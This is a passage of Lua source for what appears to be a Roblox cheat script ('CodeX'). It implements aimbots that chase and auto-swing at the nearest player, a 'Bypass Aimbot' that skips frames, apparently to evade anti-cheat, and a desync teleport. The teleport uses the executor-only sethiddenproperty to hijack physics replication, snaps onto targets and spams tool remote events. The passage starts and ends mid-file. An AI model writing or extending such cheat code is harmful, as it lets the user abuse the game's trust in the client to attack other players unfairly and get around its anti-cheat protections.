local function applyMovementAndRotation(interceptPoint, targetPos, myPos, isJumping, isExtremeBoost, isJumpBoost, isInfJump, isFloater,
                                        isErratic, isQuickTurn, isTrulyAirborne, isStrafing, isFastFalling)
    local toTarget = interceptPoint - myPos
    if toTarget.Magnitude > 0.1 then updateRotationAngular(toTarget, rootPart) end
    local actualDistance = (targetPos - myPos).Magnitude
    if autoSwingEnabled and actualDistance <= CONFIG.ActivateDistance then
        local currentTime = tick()
        if currentTime - State.LastActivationTime >= 0.3 then
            local tool = LP.Character:FindFirstChildOfClass("Tool")
            if tool then tool:Activate() end
            State.LastActivationTime = currentTime
        end
    end
    local direction = interceptPoint - myPos
    if direction.Magnitude > CONFIG.MinFollowDistance then
        local dirUnit = direction.Unit
        local currentSpeed = CONFIG.FollowSpeed
        if isJumping then currentSpeed = currentSpeed * CONFIG.JumpSpeedBoost end
        if isExtremeBoost then currentSpeed = currentSpeed * 1.3
        elseif isJumpBoost or isInfJump or isFloater then currentSpeed = currentSpeed * 1.15 end
        if isErratic then currentSpeed = currentSpeed * 0.9
        elseif isQuickTurn then currentSpeed = currentSpeed * 1.1
        elseif isTrulyAirborne and isStrafing then currentSpeed = currentSpeed * 0.95
        elseif isTrulyAirborne and isFastFalling then currentSpeed = currentSpeed * 1.15
        elseif isTrulyAirborne then currentSpeed = currentSpeed * 1.05 end
        currentSpeed = math.min(currentSpeed, CONFIG.MaxSpeed)
        rootPart.AssemblyLinearVelocity = dirUnit * currentSpeed
    else
        rootPart.AssemblyLinearVelocity = Vector3.new(0, rootPart.AssemblyLinearVelocity.Y * 0.5, 0)
    end
end

-- Main aimbot movement ported from Vynx: sticky closest-target selection,
-- short velocity prediction, vertical chase, fling recovery and swing model.
local v3TrackedTarget,v3LastTargetScan=nil,0
local v3StickyTarget,v3StickyUntil=nil,0
local function getV3AimbotTool(char)
    local preferred={"Bat","Slap","Iron Slap","Gold Slap","Diamond Slap","Emerald Slap","Ruby Slap","Dark Matter Slap","Flame Slap","Nuclear Slap","Galaxy Slap","Glitched Slap"}
    local backpack=LP:FindFirstChild("Backpack")
    for _,name in ipairs(preferred) do
        local tool=char:FindFirstChild(name) or (backpack and backpack:FindFirstChild(name))
        if tool and tool:IsA("Tool") then return tool end
    end
    for _,tool in ipairs(char:GetChildren()) do
        if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap") or tool.Name:lower():find("club") or tool.Name:lower():find("glove")) then return tool end
    end
    if backpack then
        for _,tool in ipairs(backpack:GetChildren()) do
            if tool:IsA("Tool") and (tool.Name:lower():find("bat") or tool.Name:lower():find("slap") or tool.Name:lower():find("club") or tool.Name:lower():find("glove")) then
                return tool
            end
        end
    end
end
local function getV3ClosestTarget(root)
    local closest,shortest=nil,math.huge
    for _,targetPlayer in ipairs(Players:GetPlayers()) do
        local targetChar=targetPlayer~=LP and targetPlayer.Character
        local targetRoot=targetChar and targetChar:FindFirstChild("HumanoidRootPart")
        local targetHum=targetChar and targetChar:FindFirstChildOfClass("Humanoid")
        if targetRoot and targetHum and targetHum.Health>0 then
            local distance=(targetRoot.Position-root.Position).Magnitude
            if distance<shortest then closest,shortest=targetRoot,distance end
        end
    end
    return closest
end

local function getV3StickyTarget(root)
    local now=tick()
    local function valid(target)
        if not target or not target.Parent then return false end
        local hum=target.Parent:FindFirstChildOfClass("Humanoid")
        return hum and hum.Health>0 and (target.Position-root.Position).Magnitude<=85
    end
    if valid(v3StickyTarget) and now<v3StickyUntil then return v3StickyTarget end
    if now-v3LastTargetScan<=.08 and valid(v3TrackedTarget) then return v3TrackedTarget end
    v3LastTargetScan=now
    v3TrackedTarget=getV3ClosestTarget(root)
    v3StickyTarget=v3TrackedTarget
    v3StickyUntil=now+1.25
    return v3TrackedTarget
end

local function aimbotUpdate()
    if not autoBatEnabled then stopBatAimbot(); return end
    local char=LP.Character; local root=char and char:FindFirstChild("HumanoidRootPart")
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if not root or not hum then return end
    if hum.Health<=0 then return end
    local tool=getV3AimbotTool(char)
    if tool and tool.Parent~=char then
        pcall(function() hum:EquipTool(tool) end)
    end
    local targetRoot=getV3ClosestTarget(root)
    if not targetRoot then
        v3TrackedTarget=nil;v3StickyTarget=nil
        if autoSwingEnabled and tool then pcall(function() tool:Activate() end) end
        return
    end
    hum.AutoRotate=false
    local targetVelocity,targetPosition=targetRoot.AssemblyLinearVelocity,targetRoot.Position
    if typeof(targetVelocity)~="Vector3" or targetVelocity.Magnitude<.01 then
        local legacyVelocity=nil
        pcall(function() legacyVelocity=targetRoot.Velocity end)
        targetVelocity=typeof(legacyVelocity)=="Vector3" and legacyVelocity or Vector3.zero
    end
    local predictedPosition=targetPosition+targetVelocity*.14+targetRoot.CFrame.LookVector*.3
    local direction=predictedPosition-root.Position
    local flatDirection=Vector3.new(direction.X,0,direction.Z)
    flatDirection=flatDirection.Magnitude>.01 and flatDirection.Unit or Vector3.zero
    local chaseSpeed=getK7BatAimbotSpeed()
    local desiredHeight=targetPosition.Y+3.7
    local yVelocity=(desiredHeight-root.Position.Y)*19.5+targetVelocity.Y*.8
    if hum.FloorMaterial~=Enum.Material.Air then yVelocity=math.max(yVelocity,13) end
    yVelocity=math.clamp(yVelocity,-70,110)
    local desiredVelocity=Vector3.new(flatDirection.X*chaseSpeed,yVelocity,flatDirection.Z*chaseSpeed)
    root.AssemblyLinearVelocity=root.AssemblyLinearVelocity:Lerp(desiredVelocity,.8)
    pcall(function() root.Velocity=root.AssemblyLinearVelocity end)
    local lookPrediction=targetPosition+targetVelocity*math.clamp(targetVelocity.Magnitude/150,.05,.2)
    if (lookPrediction-root.Position).Magnitude>.1 then
        local rx,ry,rz=(root.CFrame:Inverse()*CFrame.lookAt(root.Position,lookPrediction)):ToEulerAnglesXYZ()
        root.AssemblyAngularVelocity=root.CFrame:VectorToWorldSpace(Vector3.new(
            math.clamp(rx,-2.5,2.5)*42,
            math.clamp(ry,-2.5,2.5)*42,
            math.clamp(rz,-2.5,2.5)*42
        ))
    end
    local activeTool=char:FindFirstChildOfClass("Tool") or tool
    if autoSwingEnabled and activeTool then pcall(function() activeTool:Activate() end) end
end

local aimbotConn = nil

function startBatAimbot()
    if _GACC.safeBlocked and _GACC.safeBlocked() then autoBatEnabled=false;if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end;return end
    if aimbotV2Enabled and stopAimbotV2 then
        stopAimbotV2()
        if aimbotV2SetVisual then aimbotV2SetVisual(false) end
    end
    if batDesyncTpEnabled and stopBatDesyncTp then
        batDesyncTpEnabled=false;stopBatDesyncTp()
        if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end
        if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end
    end
    if autoLeftEnabled then
        autoLeftEnabled=false;stopAutoLeft()
        if autoLeftSetVisual then autoLeftSetVisual(false) end
        if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end
    end
    if autoRightEnabled then
        autoRightEnabled=false;stopAutoRight()
        if autoRightSetVisual then autoRightSetVisual(false) end
        if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end
    end
    if aimbotConn then return end
    autoBatEnabled = true
    local char = LP.Character
    local hum0=char and char:FindFirstChildOfClass("Humanoid")
    if hum0 then hum0.AutoRotate=false end
    suspendMovementSpeedForAimbot()
    aimbotConn = RunService.RenderStepped:Connect(aimbotUpdate)
end

function stopBatAimbot()
    if aimbotConn then aimbotConn:Disconnect(); aimbotConn = nil end
    autoBatEnabled = false
    local char = LP.Character
    if char then
        local hum = char:FindFirstChildOfClass("Humanoid")
        if hum then hum.AutoRotate = true end
        local root = char:FindFirstChild("HumanoidRootPart")
        if root then root.AssemblyLinearVelocity = Vector3.zero; root.AssemblyAngularVelocity = Vector3.zero end
    end
    clearSpeedLinearVelocity()
    restoreMovementSpeedAfterAimbot()
    State.TargetPlayer = nil; State.LastTargetPos = nil; State.TargetVelocity = Vector3.zero
    State.SmoothedVelocity = Vector3.zero; State.VelocityHistory = {}; State.AccelerationHistory = {}
    State.AerialVelocityHistory = {}; State.VerticalVelocityHistory = {}; State.AerialSmoothVelocity = Vector3.zero
    State.AirborneTime = 0; State.HighYVelocityTime = 0; State.PreviousDirection = nil
    State.WasAirborne = false; State.LastYVelocity = 0; State.PeakHeight = 0
    State.GroundHeight = 0; State.IsMultiJumping = false; State.LastActivationTime = 0
    v3TrackedTarget=nil; v3LastTargetScan=0; v3StickyTarget=nil; v3StickyUntil=0
end

-- Bypass Aimbot ported from K7's Anti Bat Bypass option.
local AIMBOT_V2_SLAP_NAMES={
    "Bat","Slap","Iron Slap","Gold Slap","Diamond Slap","Emerald Slap",
    "Ruby Slap","Dark Matter Slap","Flame Slap","Nuclear Slap",
    "Galaxy Slap","Glitched Slap",
}

local function findAimbotV2Bat()
    local char=LP.Character
    if not char then return nil end
    for _,name in ipairs(AIMBOT_V2_SLAP_NAMES) do
        local tool=char:FindFirstChild(name)
        if tool and tool:IsA("Tool") then return tool end
    end
    local backpack=LP:FindFirstChildOfClass("Backpack")
    if backpack then
        for _,name in ipairs(AIMBOT_V2_SLAP_NAMES) do
            local tool=backpack:FindFirstChild(name)
            if tool and tool:IsA("Tool") then
                local hum=char:FindFirstChildOfClass("Humanoid")
                if hum then pcall(function() hum:EquipTool(tool) end) end
                return tool
            end
        end
        for _,tool in ipairs(backpack:GetChildren()) do
            if tool:IsA("Tool") then
                local lower=tool.Name:lower()
                if lower:find("bat") or lower:find("slap") or lower:find("club") or lower:find("glove") then
                    local hum=char:FindFirstChildOfClass("Humanoid")
                    if hum then pcall(function() hum:EquipTool(tool) end) end
                    return tool
                end
            end
        end
    end
    for _,tool in ipairs(char:GetChildren()) do
        if tool:IsA("Tool") then
            local lower=tool.Name:lower()
            if lower:find("bat") or lower:find("slap") or lower:find("club") or lower:find("glove") then return tool end
        end
    end
    return nil
end

local function getAimbotV2ClosestRoot()
    local char=LP.Character
    local root=char and char:FindFirstChild("HumanoidRootPart")
    if not root then return nil,math.huge end
    local closest,shortest=nil,math.huge
    for _,targetPlayer in ipairs(Players:GetPlayers()) do
        if targetPlayer~=LP and targetPlayer.Character then
            local targetRoot=targetPlayer.Character:FindFirstChild("HumanoidRootPart")
            local targetHum=targetPlayer.Character:FindFirstChildOfClass("Humanoid")
            if targetRoot and targetHum and targetHum.Health>0 then
                local distance=(targetRoot.Position-root.Position).Magnitude
                if distance<shortest then closest,shortest=targetRoot,distance end
            end
        end
    end
    return closest,shortest
end

local aimbotV2SwingCooldown=false
local aimbotV2PrevAutoRotate=nil
local function aimbotV2Swing()
    if not autoSwingEnabled or aimbotV2SwingCooldown then return end
    aimbotV2SwingCooldown=true
    pcall(function()
        local char=LP.Character
        local tool=findAimbotV2Bat()
        if tool and char then
            if tool.Parent~=char then
                local hum=char:FindFirstChildOfClass("Humanoid")
                if hum then pcall(function() hum:EquipTool(tool) end) end
            end
            pcall(function() tool:Activate() end)
        end
    end)
    task.delay(.03,function() aimbotV2SwingCooldown=false end)
end

local function stopAimbotV2Internal()
    aimbotV2Enabled=false
    if aimbotV2Conn then
        pcall(function() aimbotV2Conn:Disconnect() end)
        aimbotV2Conn=nil
    end
    aimbotV2SwingCooldown=false
    local char=LP.Character
    local root=char and char:FindFirstChild("HumanoidRootPart")
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if root then
        root.AssemblyLinearVelocity=Vector3.zero
        root.AssemblyAngularVelocity=Vector3.zero
    end
    if hum then hum.AutoRotate=aimbotV2PrevAutoRotate==nil and true or aimbotV2PrevAutoRotate end
    aimbotV2PrevAutoRotate=nil
    restoreMovementSpeedAfterAimbot()
end

stopAimbotV2=function()
    stopAimbotV2Internal()
end

startAimbotV2=function()
    if _GACC.safeBlocked and _GACC.safeBlocked() then
        aimbotV2Enabled=false
        return false
    end
    if aimbotV2Conn then return true end
    if autoBatEnabled then
        stopBatAimbot()
        if autoBatSetVisual then autoBatSetVisual(false) end
        if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end
    end
    if batDesyncTpEnabled then
        batDesyncTpEnabled=false
        stopBatDesyncTp()
        if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end
        if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end
    end
    if autoLeftEnabled then
        autoLeftEnabled=false;stopAutoLeft()
        if autoLeftSetVisual then autoLeftSetVisual(false) end
        if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end
    end
    if autoRightEnabled then
        autoRightEnabled=false;stopAutoRight()
        if autoRightSetVisual then autoRightSetVisual(false) end
        if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end
    end
    aimbotV2Enabled=true
    local char0=LP.Character
    local hum0=char0 and char0:FindFirstChildOfClass("Humanoid")
    if hum0 then aimbotV2PrevAutoRotate=hum0.AutoRotate;hum0.AutoRotate=false end
    suspendMovementSpeedForAimbot()
    local bypassTick=0
    aimbotV2Conn=RunService.Heartbeat:Connect(function()
        if not aimbotV2Enabled then stopAimbotV2Internal();return end
        bypassTick=bypassTick+1
        if bypassTick%8==0 then return end
        local char=LP.Character
        local hum=char and char:FindFirstChildOfClass("Humanoid")
        local root=char and char:FindFirstChild("HumanoidRootPart")
        if not char or not hum or not root then return end

        hum.AutoRotate=false
        if not char:FindFirstChildOfClass("Tool") then
            local tool=findAimbotV2Bat()
            if tool then pcall(function() hum:EquipTool(tool) end) end
        end

        local target,targetDistance=getAimbotV2ClosestRoot()
        if not target then return end
        local myPosition=root.Position
        local targetPosition=target.Position
        local difference=targetPosition-myPosition
        local flatDifference=Vector3.new(difference.X,0,difference.Z)
        local flatDirection=flatDifference.Magnitude>0 and flatDifference.Unit or Vector3.zero
        local speed=getK7BypassAimbotSpeed()
        local desiredHeight=targetPosition.Y+3.7
        local yVelocity=(desiredHeight-myPosition.Y)*19.5
        if hum.FloorMaterial~=Enum.Material.Air then yVelocity=math.max(yVelocity,13) end
        yVelocity=math.clamp(yVelocity,-70,110)
        local desiredVelocity=Vector3.new(flatDirection.X*speed,yVelocity,flatDirection.Z*speed)
        root.AssemblyLinearVelocity=root.AssemblyLinearVelocity:Lerp(desiredVelocity,.8)
        if difference.Magnitude>.1 then
            local rx,ry,rz=(root.CFrame:Inverse()*CFrame.lookAt(myPosition,targetPosition)):ToEulerAnglesXYZ()
            root.AssemblyAngularVelocity=root.CFrame:VectorToWorldSpace(Vector3.new(
                math.clamp(rx,-2.5,2.5)*42,
                math.clamp(ry,-2.5,2.5)*42,
                math.clamp(rz,-2.5,2.5)*42
            ))
        end
        if targetDistance<=8 then aimbotV2Swing() end
    end)
    return true
end

_G.__CODEX_AIMBOT_TEARDOWN=function()
    pcall(function() if stopBatAimbot then stopBatAimbot() end end)
    pcall(function() if stopAimbotV2 then stopAimbotV2() end end)
end

-- Mirror TP Down watches every opponent for a three-stud downward drop while
-- one of the supported aimbot modes is active.
local function mirrorTpAimbotActive()
    return autoBatEnabled or aimbotV2Enabled or batDesyncTpEnabled
end

local function mirrorTpTeleportDown()
    local char=LP.Character
    local root=char and char:FindFirstChild("HumanoidRootPart")
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if not root or not hum or hum.Health<=0 then return end
    local now=tick()
    if now-mirrorTpLastTeleport<0.08 then return end
    mirrorTpLastTeleport=now
    local _,yaw=root.CFrame:ToEulerAnglesYXZ()
    root.CFrame=CFrame.new(root.Position.X,-7.00,root.Position.Z)*CFrame.Angles(0,yaw,0)
    root.AssemblyLinearVelocity=Vector3.zero
    root.AssemblyAngularVelocity=Vector3.zero
end

local function mirrorTpUpdate()
    if not mirrorTpDownEnabled or not mirrorTpAimbotActive() then
        table.clear(mirrorTpPreviousY)
        return
    end
    for _,targetPlayer in ipairs(Players:GetPlayers()) do
        if targetPlayer~=LP and targetPlayer.Character then
            local targetRoot=targetPlayer.Character:FindFirstChild("HumanoidRootPart")
            if targetRoot then
                local currentY=targetRoot.Position.Y
                local previousY=mirrorTpPreviousY[targetPlayer.UserId]
                if previousY and previousY-currentY>=3 then
                    pcall(mirrorTpTeleportDown)
                    table.clear(mirrorTpPreviousY)
                    return
                end
                mirrorTpPreviousY[targetPlayer.UserId]=currentY
            else
                mirrorTpPreviousY[targetPlayer.UserId]=nil
            end
        end
    end
end

Players.PlayerRemoving:Connect(function(player)
    mirrorTpPreviousY[player.UserId]=nil
end)

startMirrorTpDown=function()
    mirrorTpDownEnabled=true
    if not mirrorTpDownConn then mirrorTpDownConn=RunService.Heartbeat:Connect(mirrorTpUpdate) end
end

stopMirrorTpDown=function()
    mirrorTpDownEnabled=false
    table.clear(mirrorTpPreviousY)
    if mirrorTpDownConn then
        pcall(function() mirrorTpDownConn:Disconnect() end)
        mirrorTpDownConn=nil
    end
end

local batDesyncTpConn = nil
local batDesyncTpCharConn = nil
local batDesyncTpPrevAutoRotate = nil
local sureHitCD = false
local HIT_CD = 0.045

local function getBatDesync()
    local char=LP.Character; if not char then return nil end
    local tool=char:FindFirstChild("Bat"); if tool then return tool end
    for _,candidate in ipairs(char:GetChildren()) do
        if candidate:IsA("Tool") and (candidate.Name:lower():find("bat") or candidate.Name:lower():find("slap") or candidate.Name:lower():find("club")) then return candidate end
    end
    local bp2=LP:FindFirstChild("Backpack")
    if bp2 then
        tool=bp2:FindFirstChild("Bat"); if tool then tool.Parent=char; return tool end
        for _,candidate in ipairs(bp2:GetChildren()) do
            if candidate:IsA("Tool") and (candidate.Name:lower():find("bat") or candidate.Name:lower():find("slap") or candidate.Name:lower():find("club")) then
                pcall(function() candidate.Parent=char end)
                return candidate
            end
        end
    end
    return nil
end

local function tryHitBatDesync()
    if sureHitCD then return end
    sureHitCD=true
    pcall(function()
        local bat=getBatDesync()
        if not bat then return end
        for _=1,3 do
            pcall(function() bat:Activate() end)
            local ev=bat:FindFirstChildWhichIsA("RemoteEvent")
            if ev then pcall(function() ev:FireServer() end) end
            local rf=bat:FindFirstChildWhichIsA("RemoteFunction")
            if rf then pcall(function() rf:InvokeServer() end) end
        end
    end)
    task.delay(HIT_CD,function() sureHitCD=false end)
end

local function getClosestPlayerDesync()
    local char = LP.Character
    if not char then return nil,math.huge end
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return nil,math.huge end
    local cp,cd=nil,math.huge
    for _,p in pairs(Players:GetPlayers()) do
        if p~=LP and p.Character then
            local tr=p.Character:FindFirstChild("HumanoidRootPart")
            local th=p.Character:FindFirstChildOfClass("Humanoid")
            if tr and th and th.Health>0 then local d=(hrp.Position-tr.Position).Magnitude; if d<cd then cd=d; cp=p end end
        end
    end
    return cp,cd
end

local function batDesyncTpUpdate()
    if not batDesyncTpEnabled then stopBatDesyncTp(); return end
    local char = LP.Character
    if not char then return end
    local hrp = char:FindFirstChild("HumanoidRootPart")
    if not hrp then return end

    local target,dist=getClosestPlayerDesync()
    if target and target.Character then
        local tr=target.Character:FindFirstChild("HumanoidRootPart")
        if tr then
            if sethiddenproperty then
                pcall(function() sethiddenproperty(hrp, "PhysicsRepRootPart", tr) end)
            end
            local targetPos = tr.Position + Vector3.new(0, 0.04, 0)
            if (hrp.Position - targetPos).Magnitude > 4 then
                hrp.CFrame = CFrame.new(targetPos)
            end
            local cam = workspace.CurrentCamera
            if cam then
                cam.CFrame = CFrame.new(cam.CFrame.Position, tr.Position)
            end
            tryHitBatDesync()
        end
    end
end

function startBatDesyncTp()
    if _GACC.safeBlocked and _GACC.safeBlocked() then batDesyncTpEnabled=false;if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;return end
    if batDesyncTpConn then return end
    batDesyncTpEnabled = true
    local char=LP.Character; local hum=char and char:FindFirstChildOfClass("Humanoid")
    if hum then batDesyncTpPrevAutoRotate=hum.AutoRotate;hum.AutoRotate=false end
    if batDesyncTpCharConn then batDesyncTpCharConn:Disconnect() end
    batDesyncTpCharConn=LP.CharacterAdded:Connect(function(newChar)
        if not batDesyncTpEnabled then return end
        local newHum=newChar:WaitForChild("Humanoid",5)
        if newHum then batDesyncTpPrevAutoRotate=newHum.AutoRotate;newHum.AutoRotate=false end
    end)
    batDesyncTpConn = RunService.Heartbeat:Connect(batDesyncTpUpdate)
end

function stopBatDesyncTp()
    if batDesyncTpConn then batDesyncTpConn:Disconnect(); batDesyncTpConn = nil end
    if batDesyncTpCharConn then batDesyncTpCharConn:Disconnect();batDesyncTpCharConn=nil end
    batDesyncTpEnabled = false
    sureHitCD = false
    local char=LP.Character;local root=char and char:FindFirstChild("HumanoidRootPart")
    if root then
        if sethiddenproperty then pcall(function() sethiddenproperty(root,"PhysicsRepRootPart",nil) end) end
        root.AssemblyLinearVelocity=Vector3.zero;root.AssemblyAngularVelocity=Vector3.zero
    end
    local hum=char and char:FindFirstChildOfClass("Humanoid")
    if hum then hum.AutoRotate=batDesyncTpPrevAutoRotate==nil and true or batDesyncTpPrevAutoRotate end
    batDesyncTpPrevAutoRotate=nil
end

function queueAutoBatStart() startBatAimbot() end

function resetAutoBatMotion()
    local char = LP.Character
    if char then
        local root = char:FindFirstChild("HumanoidRootPart")
        local hum = char:FindFirstChildOfClass("Humanoid")
        if root then root.AssemblyLinearVelocity = root.AssemblyLinearVelocity * 0.3; root.AssemblyAngularVelocity = Vector3.zero end
        if hum then hum.AutoRotate = true end
    end
end

startAutoSwingLoop = function() end
stopAutoSwingLoop = function() end
swingCurrentBat = function() end

LP.CharacterAdded:Connect(function(char)
    if autoBatEnabled then task.wait(0.5); startBatAimbot() end
    if aimbotV2Enabled and not aimbotV2Conn then task.wait(0.5); startAimbotV2() end
end)
end)() 

_GACC.safeBlockedTools={bat=true,slap=true,sword=true,gun=true,pistol=true,rifle=true,medusa=true,hammer=true,axe=true,knife=true,katana=true,blade=true,fist=true,coil=true,boombox=true}
_GACC.inDuelCountdown=function()
    local ok,label=pcall(function() return LP.PlayerGui:FindFirstChild("DuelsMachineTopFrame").DuelsMachineTopFrame.Timer.Label end)
    if not ok or not label then return false end
    local text=tostring(label.Text or ""):upper():gsub("^%s+",""):gsub("%s+$","")
    if text=="GO" or text=="START" or text=="READY" then return true end
    local number=tonumber(text)
    return number~=nil and number>=0 and number<=10
end

_GACC.hasHeldBrainrot=function()
    if LP:GetAttribute("Stealing")==true or LP:GetAttribute("AntiKick")==true then return true end
    local char=LP.Character;if not char then return false end
    if char:GetAttribute("Stealing")==true then return true end
    for _,name in ipairs({"Carrying","IsCarrying","Grabbed","Holding","StealHold","HasGrab"}) do
        local value=char:FindFirstChild(name,true)
        if value and ((value:IsA("BoolValue") and value.Value) or (value:IsA("ObjectValue") and value.Value) or (value:IsA("StringValue") and value.Value~="")) then return true end
    end
    for _,obj in ipairs(char:GetChildren()) do
        local name=obj.Name:lower()
        if obj:IsA("Tool") then
            local blocked=false
            for word in pairs(_GACC.safeBlockedTools) do if name:find(word,1,true) then blocked=true;break end end
            if not blocked then return true end
        elseif obj:IsA("Model") and obj:FindFirstChildWhichIsA("BasePart",true) then
            if name:find("brainrot") or name:find("animal") or name:find("carry") or name:find("grab") or name:find("steal") or name:find("hold") then return true end
        end
    end
    return false
end

-- Vynx-style Safe Mode helpers.  Safe Mode locks movement/combat features
-- while a carryable brainrot is held or the duel countdown is active.
_GACC.safeModeGetCountdownLabel=function()
    local ok,label=pcall(function()
        local pg=LP:FindFirstChild("PlayerGui")
        local top=pg and pg:FindFirstChild("DuelsMachineTopFrame")
        local inner=top and top:FindFirstChild("DuelsMachineTopFrame")
        local timer=inner and inner:FindFirstChild("Timer")
        return timer and timer:FindFirstChild("Label")
    end)
    return ok and label or nil
end

_GACC.safeModeCountdownNumber=function(text)
    text=tostring(text or ""):upper():gsub("^%s+",""):gsub("%s+$","")
    if text=="GO" or text=="START" or text=="READY" then return 0 end
    local number=tonumber(text)
    return number
end

_GACC.safeModeInDuelCountdown=function()
    local label=_GACC.safeModeGetCountdownLabel()
    if not label then return false end
    local number=_GACC.safeModeCountdownNumber(label.Text)
    return number~=nil and number>=0 and number<=10
end

_GACC.safeModeIsCarryableTool=function(tool)
    if not tool or not tool:IsA("Tool") then return false end
    local name=tostring(tool.Name or ""):lower()
    return name:find("brainrot",1,true)~=nil
        or name:find("skibidi",1,true)~=nil
        or name:find("toilet",1,true)~=nil
end

_GACC.safeModeHoldingBrainrot=function()
    if LP:GetAttribute("Stealing")==true or LP:GetAttribute("AntiKick")==true then return true end
    local char=LP.Character
    if not char then return false end
    if char:GetAttribute("Stealing")==true then return true end
    for _,name in ipairs({"Carrying","IsCarrying","Grabbed","Holding","StealHold","HasGrab"}) do
        local value=char:FindFirstChild(name,true)
        if value and ((value:IsA("BoolValue") and value.Value)
            or (value:IsA("ObjectValue") and value.Value)
            or (value:IsA("StringValue") and value.Value~="")) then
            return true
        end
    end
    for _,obj in ipairs(char:GetChildren()) do
        if _GACC.safeModeIsCarryableTool(obj) then return true end
        local name=tostring(obj.Name or ""):lower()
        if obj:IsA("Model") and obj:FindFirstChildWhichIsA("BasePart",true)
            and (name:find("brainrot") or name:find("animal") or name:find("carry")
                or name:find("grab") or name:find("steal") or name:find("hold")) then
            return true
        end
    end
    return false
end

-- Keep the older public names used by CodeX's existing movement guards.
_GACC.inDuelCountdown=_GACC.safeModeInDuelCountdown
_GACC.hasHeldBrainrot=_GACC.safeModeHoldingBrainrot

_GACC.safeModeIsLocked=function()
    if not _GACC.safeModeEnabled then
        _GACC.safeModeActive=false
        return false
    end
    local locked=_GACC.safeModeHoldingBrainrot() or _GACC.safeModeInDuelCountdown()
    _GACC.safeModeActive=locked
    return locked
end

-- Keep manual Carry Mode separate from the temporary Auto Carry flag.
-- Otherwise auto-carry cleanup can turn CS off on the next render frame.
_GACC.manualCarryMode=false

_GACC.safeModeTryStart=function()
    if _GACC.safeModeIsLocked() then
        _GACC.enforceSafeMode()
        return false
    end
    return true
end

_GACC.enableSafeMode=function()
    _GACC.safeModeEnabled=true
end

_GACC.disableSafeMode=function()
    _GACC.safeModeEnabled=false
    _GACC.safeModeActive=false
end

_GACC.safeBlocked=function()
    return _GACC.safeModeIsLocked()
end

_GACC.enforceSafeMode=function()
    if not _GACC.safeBlocked() then return end
    if autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
    if aimbotV2Enabled then aimbotV2Enabled=false;if stopAimbotV2 then stopAimbotV2() end;if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
    if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
    if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
    if batDesyncTpEnabled then stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
end

task.spawn(function()
    while task.wait(.1) do
        brainrotDetected=_GACC.hasHeldBrainrot() or _GACC.inDuelCountdown()
        _GACC.safeModeActive=_GACC.safeModeEnabled and brainrotDetected
        if _GACC.safeModeActive then _GACC.enforceSafeMode() end
    end
end)
;(function()
    -- Auto Carry owns the carry flag only while its own detector is active.
    -- Keeping that ownership explicit prevents the render loop from
    -- immediately undoing manual Carry Mode.
    local state={currentActive=nil,autoCarryLast=nil,watchUntil=0}

    local function setAutoCarryState(active)
        if _GACC.manualCarryMode then return end
        if state.currentActive==active and carrySpeedActive==active then return end
        state.currentActive=active
        carrySpeedActive=active
        if refreshSpeedModeLabel then refreshSpeedModeLabel() end
        if _GACC.safeCarryVisual then _GACC.safeCarryVisual(active) end
        if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(active) end
    end

    local function isIgnoredTool(name)
        local lower=tostring(name or ""):lower()
        return lower:find("bat",1,true) or lower:find("slap",1,true) or lower:find("medusa",1,true) or lower:find("head",1,true) or lower:find("stone",1,true)
    end

    _GACC.autoCarryDetect=function()
        local char=LP.Character;if not char then return false end
        for _,name in ipairs({"Carrying","IsCarrying","Grabbed","Holding","StealHold","HasGrab"}) do
            local value=char:FindFirstChild(name,true)
            if value and ((value:IsA("BoolValue") and value.Value) or (value:IsA("ObjectValue") and value.Value) or (value:IsA("StringValue") and value.Value~="")) then return true end
        end
        for _,child in ipairs(char:GetChildren()) do
            local lower=child.Name:lower()
            if child:IsA("Model") and child:FindFirstChildWhichIsA("BasePart",true) then
                if (child:FindFirstChildOfClass("Humanoid") and child:FindFirstChild("HumanoidRootPart")) or lower:find("brainrot") or lower:find("animal") or lower:find("carry") or lower:find("grab") or lower:find("steal") or lower:find("hold") then return true end
            elseif child:IsA("Tool") and not isIgnoredTool(child.Name) then return true end
        end
        return false
    end

    local function disableCarry()
        state.watchUntil=0
        state.autoCarryLast=nil
        state.currentActive=nil
        if _GACC.manualCarryMode then return end
        if carrySpeedActive then
            carrySpeedActive=false
            if refreshSpeedModeLabel then refreshSpeedModeLabel() end
            if _GACC.safeCarryVisual then _GACC.safeCarryVisual(false) end
            if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(false) end
        end
    end

    _GACC.autoCarryWatch=function(seconds)
        if not _GACC.autoCarrySpeedEnabled then return end
        state.watchUntil=tick()+(seconds or 1.25)
    end
    _GACC.disableAutoCarry=disableCarry

    local function isMyPlotByName(plotName)
        local plots=workspace:FindFirstChild("Plots")
        local plot=plots and plots:FindFirstChild(plotName)
        if not plot then return false end
        local sign=plot:FindFirstChild("PlotSign")
        local yourBase=sign and sign:FindFirstChild("YourBase")
